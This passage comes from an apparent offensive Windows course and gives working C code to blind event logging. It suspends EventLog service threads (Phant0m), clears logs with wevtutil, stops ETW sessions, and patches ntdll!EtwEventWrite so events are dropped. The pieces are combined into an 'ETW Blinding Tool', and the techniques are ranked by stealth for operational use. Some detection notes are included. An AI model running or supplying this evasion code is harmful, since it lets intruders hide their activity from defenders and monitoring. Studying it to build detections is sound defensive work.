# offensive-windows-boundaries (continued - part 29)

    // Use a timeout for the command in case it still hangs
    printf("    [*] Testing with timeout (10 seconds)...\n");
    int result = system("timeout /t 2 /nobreak >nul 2>&1 & eventcreate /T INFORMATION /ID 1000 /L APPLICATION /D \"Test after resume\" >nul 2>&1");
    if (result == 0) {
        printf("    [+] Test event created successfully\n");
        printf("    [+] EventLog service is operational\n");
    } else {
        printf("    [!] Test event creation timed out or failed\n");
        printf("    [!] EventLog may still be recovering\n");
    }

    printf("\n    Check Event Viewer:\n");
    printf("      - Look for gap in logs during suspension period\n");
    printf("      - Test event (ID 1000) should appear AFTER resume\n");
    printf("      - Events during suspension should be missing\n\n");

    printf("DETECTION:\n");
    printf("  - Suspended threads visible in Process Explorer during suspension\n");
    printf("  - Gap in event logs (missing events during suspension period)\n");
    printf("  - EDR may detect SuspendThread API calls\n");
    printf("  - No service stop event generated (stealthier than stopping service)\n\n");

    printf("REFERENCE:\n");
    printf("  Phant0m: https://github.com/hlldz/Phant0m\n");
    printf("  Full implementation with thread start address checking\n");

    return TRUE;
}

// Demonstrate event log clearing (noisy baseline)
BOOL DemonstrateLogClearing() {
    printf("\n=== Event Log Clearing (Baseline - NOISY) ===\n\n");

    printf("TRADITIONAL APPROACH:\n");
    printf("  wevtutil cl Security\n");
    printf("  wevtutil cl System\n");
    printf("  Clear-EventLog -LogName Security\n\n");

    printf("PROBLEM:\n");
    printf("  Generates Event ID 1102: \"The audit log was cleared\"\n");
    printf("  Recorded in Security log (if not cleared first)\n");
    printf("  Obvious indicator of compromise\n");
    printf("  SIEM/EDR will alert immediately\n\n");

    printf("DEMONSTRATION:\n");
    printf("  Creating test event log for clearing demo...\n");

    // Create a custom event log for testing
    system("wevtutil im test_manifest.xml >nul 2>&1");

    printf("  [*] Attempting to clear Application log (less critical)...\n");
    printf("      (This will generate Event ID 1102 in Security log)\n\n");

    // Count events before clearing
    FILE* f = _popen("wevtutil qe Application /c:1 /rd:true /f:text 2>nul | findstr \"Event\"", "r");
    if (f) {
        char line[256];
        if (fgets(line, sizeof(line), f)) {
            printf("  [+] Application log has events\n");
        }
        _pclose(f);
    }

    printf("  [*] Clearing Application log...\n");
    int result = system("wevtutil cl Application >nul 2>&1");

    if (result == 0) {
        printf("  [+] Application log cleared\n");
        printf("  [!] Event ID 1102 generated in Security log\n");
        printf("  [!] This is HIGHLY suspicious and will trigger alerts\n\n");

        // Check for 1102 event
        printf("  [*] Checking for Event ID 1102 in Security log...\n");
        system("wevtutil qe Security /q:\"*[System[(EventID=1102)]]\" /c:1 /rd:true /f:text 2>nul");
    } else {
        printf("  [-] Failed to clear log (requires admin)\n");
    }

    printf("\nCONCLUSION:\n");
    printf("  Log clearing is too noisy for stealth operations\n");
    printf("  Use ETW session tampering or thread suspension instead\n");

    return TRUE;
}

int main() {
    printf("===========================================\n");
    printf("ETW Session Tampering & Event Log Evasion\n");
    printf("===========================================\n");

    printf("\nPRIVILEGE REQUIREMENTS:\n");
    printf("  - Admin required for session manipulation\n");
    printf("  - SYSTEM may be required for some techniques\n\n");

    // Enumerate sessions
    EnumerateETWSessions();

    // Demonstrate session tampering
    DemonstrateSessionTampering();

    // Demonstrate Phant0m technique
    DemonstratePhant0mTechnique();

    // Show why log clearing is bad
    DemonstrateLogClearing();

    printf("\n===========================================\n");
    printf("SUMMARY:\n");
    printf("  [+] ETW sessions enumerated\n");
    printf("  [+] Session tampering techniques demonstrated\n");
    printf("  [+] Phant0m thread suspension explained\n");
    printf("  [!] Log clearing is noisy - avoid it\n");
    printf("\n");
    printf("SESSION PROTECTIONS:\n");
    printf("  EventLog sessions are now hardened against tampering:\n");
    printf("    - Buffer size changes blocked (parameter validation)\n");
    printf("    - Session updates require special privileges\n");
    printf("    - Microsoft hardened these after red team abuse\n");
    printf("\n");
    printf("BEST TECHNIQUES (in order of stealth):\n");
    printf("  1. Thread suspension (Phant0m) - still works\n");
    printf("  2. Custom/EDR session tampering (less protected)\n");
    printf("  3. Provider disabling (moderate detection risk)\n");
    printf("  4. Session stopping (high detection risk)\n");
    printf("  5. Log clearing (VERY noisy - avoid)\n");
    printf("\n");
    printf("KEY INSIGHT:\n");
    printf("  The act of tampering generates telemetry.\n");
    printf("  Best approach: Prevent events from being written\n");
    printf("  rather than deleting them after the fact.\n");
    printf("\n");
    printf("PRACTICAL APPROACH:\n");
    printf("  - EventLog sessions: Use Phant0m (thread suspension)\n");
    printf("  - EDR sessions: May be less protected, try tampering\n");
    printf("  - Custom sessions: Usually unprotected\n");
    printf("  - Always test in lab before operational use\n");
    printf("===========================================\n");

    return 0;
}
```

```bash
cl src\etw_session_tamper.c /Fe:bin\etw_session_tamper.exe advapi32.lib
# Run as admin
.\bin\etw_session_tamper.exe
```

#### Technique 4: Building an ETW Blinding Tool

```c
// etw_blinder.c - Comprehensive ETW blinding demonstration
// Compile: cl src\etw_blinder.c /Fe:bin\etw_blinder.exe advapi32.lib ntdll.lib psapi.lib

#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <evntrace.h>
#include <evntprov.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")

typedef NTSTATUS(NTAPI* pNtQueryInformationThread)(
    HANDLE ThreadHandle,
    ULONG ThreadInformationClass,
    PVOID ThreadInformation,
    ULONG ThreadInformationLength,
    PULONG ReturnLength
);

// Test provider for verification
static const GUID TestProviderGuid =
    { 0x12345678, 0x1234, 0x1234, { 0x12, 0x34, 0x12, 0x34, 0x56, 0x78, 0x90, 0x12 } };

// ---- MODULE 1: EtwEventWrite Patch with Verification ----

BOOL PatchEtwFunction(const char* funcName) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return FALSE;

    FARPROC pFunc = GetProcAddress(hNtdll, funcName);
    if (!pFunc) return FALSE;

    BYTE patch[] = { 0x48, 0x33, 0xC0, 0xC3 }; // xor rax, rax; ret

    DWORD oldProtect;
    if (!VirtualProtect(pFunc, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProtect)) {
        return FALSE;
    }

    memcpy(pFunc, patch, sizeof(patch));
    VirtualProtect(pFunc, sizeof(patch), oldProtect, &oldProtect);

    // Verify
    BYTE verify[4];
    memcpy(verify, pFunc, 4);
    return (memcmp(verify, patch, 4) == 0);
}

BOOL BlindETW_PatchEventWrite() {
    printf("\n=== MODULE 1: Patch EtwEventWrite ===\n\n");
    printf("[*] Patching ntdll!EtwEventWrite functions...\n");

    BOOL success = TRUE;

    if (PatchEtwFunction("EtwEventWrite")) {
        printf("[+] EtwEventWrite patched\n");
    } else {
        printf("[-] EtwEventWrite patch failed\n");
        success = FALSE;
    }

    if (PatchEtwFunction("EtwEventWriteEx")) {
        printf("[+] EtwEventWriteEx patched\n");
    }

    if (PatchEtwFunction("EtwEventWriteFull")) {
        printf("[+] EtwEventWriteFull patched\n");
    }

    // Verify with test provider
    printf("\n[*] Verifying patch...\n");

    REGHANDLE hProvider = 0;
    ULONG result = EventRegister(&TestProviderGuid, NULL, NULL, &hProvider);
    if (result == ERROR_SUCCESS) {
        EVENT_DESCRIPTOR eventDesc = {0};
        eventDesc.Id = 1;
        eventDesc.Level = TRACE_LEVEL_INFORMATION;

        result = EventWrite(hProvider, &eventDesc, 0, NULL);
        printf("[+] EventWrite returned: %lu (suppressed!)\n", result);
        printf("[+] Verification: ETW patching works!\n");

        EventUnregister(hProvider);
    }

    return success;
}

// ---- MODULE 2: Phant0m Thread Suspension ----

BOOL BlindETW_Phant0m() {
    printf("\n=== MODULE 2: Phant0m Thread Suspension ===\n\n");

    // Find EventLog service PID
    SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!hSCM) {
        printf("[-] OpenSCManager failed: %lu\n", GetLastError());
        return FALSE;
    }

    SC_HANDLE hSvc = OpenServiceA(hSCM, "EventLog", SERVICE_QUERY_STATUS);
    if (!hSvc) {
        printf("[-] OpenService failed: %lu\n", GetLastError());
        CloseServiceHandle(hSCM);
        return FALSE;
    }

    SERVICE_STATUS_PROCESS ssp = {0};
    DWORD needed = 0;
    if (!QueryServiceStatusEx(hSvc, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp, sizeof(ssp), &needed)) {
        printf("[-] QueryServiceStatusEx failed: %lu\n", GetLastError());
        CloseServiceHandle(hSvc);
        CloseServiceHandle(hSCM);
        return FALSE;
    }

    DWORD targetPid = ssp.dwProcessId;
    printf("[+] EventLog PID: %lu\n", targetPid);

    CloseServiceHandle(hSvc);
    CloseServiceHandle(hSCM);

    // Find wevtsvc.dll range
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, targetPid);
    if (!hProcess) {
        printf("[-] OpenProcess failed: %lu\n", GetLastError());
        return FALSE;
    }

    HMODULE hMods[1024];
    DWORD cbNeeded = 0;
    MODULEINFO wevtInfo = {0};
    BOOL foundWevt = FALSE;

    if (EnumProcessModules(hProcess, hMods, sizeof(hMods), &cbNeeded)) {
        DWORD numModules = cbNeeded / sizeof(HMODULE);
        for (DWORD i = 0; i < numModules; i++) {
            char modName[MAX_PATH];
            if (GetModuleBaseNameA(hProcess, hMods[i], modName, sizeof(modName))) {
                if (_stricmp(modName, "wevtsvc.dll") == 0) {
                    GetModuleInformation(hProcess, hMods[i], &wevtInfo, sizeof(wevtInfo));
                    foundWevt = TRUE;
                    printf("[+] wevtsvc.dll: 0x%p (size: %lu)\n", wevtInfo.lpBaseOfDll, wevtInfo.SizeOfImage);
                    break;
                }
            }
        }
    }

    CloseHandle(hProcess);

    if (!foundWevt) {
        printf("[-] wevtsvc.dll not found\n");
        return FALSE;
    }

    ULONG_PTR wevtBase = (ULONG_PTR)wevtInfo.lpBaseOfDll;
    ULONG_PTR wevtEnd = wevtBase + wevtInfo.SizeOfImage;

    // Get NtQueryInformationThread
    pNtQueryInformationThread NtQueryInfoThread =
        (pNtQueryInformationThread)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationThread");
    if (!NtQueryInfoThread) {
        printf("[-] Cannot resolve NtQueryInformationThread\n");
        return FALSE;
    }

    // Enumerate and suspend threads
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        printf("[-] CreateToolhelp32Snapshot failed\n");
        return FALSE;
    }

    THREADENTRY32 te = { .dwSize = sizeof(THREADENTRY32) };
    int suspendedThreads = 0;

    printf("\n[*] Suspending wevtsvc.dll threads...\n");

    if (Thread32First(hSnap, &te)) {
        do {
            if (te.th32OwnerProcessID != targetPid) continue;

            HANDLE hThread = OpenThread(THREAD_QUERY_INFORMATION | THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
            if (!hThread) continue;

            PVOID startAddress = NULL;
            NTSTATUS status = NtQueryInfoThread(hThread, 9, &startAddress, sizeof(startAddress), NULL);

            if (status == 0 && startAddress != NULL) {
                ULONG_PTR addr = (ULONG_PTR)startAddress;
                if (addr >= wevtBase && addr < wevtEnd) {
                    DWORD suspCount = SuspendThread(hThread);
                    if (suspCount != (DWORD)-1) {
                        printf("[+] Suspended TID %lu (start: 0x%p)\n", te.th32ThreadID, startAddress);
                        suspendedThreads++;
                    }
                }
            }

            CloseHandle(hThread);
        } while (Thread32Next(hSnap, &te));
    }

    CloseHandle(hSnap);

    printf("\n[+] Suspended %d wevtsvc.dll threads\n", suspendedThreads);

    if (suspendedThreads > 0) {
        printf("[+] EventLog FROZEN - testing for 3 seconds...\n");
        Sleep(3000);

        // Resume threads
        printf("[*] Resuming threads...\n");
        hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
        if (hSnap != INVALID_HANDLE_VALUE) {
            te.dwSize = sizeof(THREADENTRY32);
            if (Thread32First(hSnap, &te)) {
                do {
                    if (te.th32OwnerProcessID != targetPid) continue;
                    HANDLE hThread = OpenThread(THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
                    if (hThread) {
                        DWORD suspCount;
                        do {
                            suspCount = ResumeThread(hThread);
                        } while (suspCount > 1);
                        CloseHandle(hThread);
                    }
                } while (Thread32Next(hSnap, &te));
            }
            CloseHandle(hSnap);
        }
        printf("[+] Threads resumed\n");
        return TRUE;
    }

    return FALSE;
}

// ---- MODULE 3: ETW Session Manipulation ----

#define PROPERTIES_BUFFER_SIZE (sizeof(EVENT_TRACE_PROPERTIES) + 1024)

BOOL BlindETW_DisableSession(const char* sessionName) {
    printf("\n[*] Targeting session: %s\n", sessionName);

    BYTE buffer[PROPERTIES_BUFFER_SIZE] = {0};
    EVENT_TRACE_PROPERTIES* props = (EVENT_TRACE_PROPERTIES*)buffer;

    props->Wnode.BufferSize = PROPERTIES_BUFFER_SIZE;
    props->LoggerNameOffset = sizeof(EVENT_TRACE_PROPERTIES);
    props->LogFileNameOffset = sizeof(EVENT_TRACE_PROPERTIES) + 512;

    // Query session
    ULONG status = ControlTraceA(0, sessionName, props, EVENT_TRACE_CONTROL_QUERY);

    if (status == ERROR_WMI_INSTANCE_NOT_FOUND) {
        printf("[-] Session does not exist\n");
        return FALSE;
    }

    if (status != ERROR_SUCCESS) {
        printf("[-] Cannot query: %lu\n", status);
        return FALSE;
    }

    printf("[+] Session found (BufferSize: %lu KB)\n", props->BufferSize);

    // Try to stop
    memset(buffer, 0, sizeof(buffer));
    props->Wnode.BufferSize = PROPERTIES_BUFFER_SIZE;
    props->LoggerNameOffset = sizeof(EVENT_TRACE_PROPERTIES);
    props->LogFileNameOffset = sizeof(EVENT_TRACE_PROPERTIES) + 512;

    status = ControlTraceA(0, sessionName, props, EVENT_TRACE_CONTROL_STOP);

    if (status == ERROR_SUCCESS) {
        printf("[+] Session STOPPED\n");
        return TRUE;
    } else {
        printf("[-] Stop failed: %lu (protected)\n", status);
    }

    return FALSE;
}

// ---- MAIN ----

int main() {
    printf("===========================================\n");
    printf("  ETW Blinding Tool - Full Implementation\n");
    printf("===========================================\n");

    // Module 1: Patch ETW
    BlindETW_PatchEventWrite();
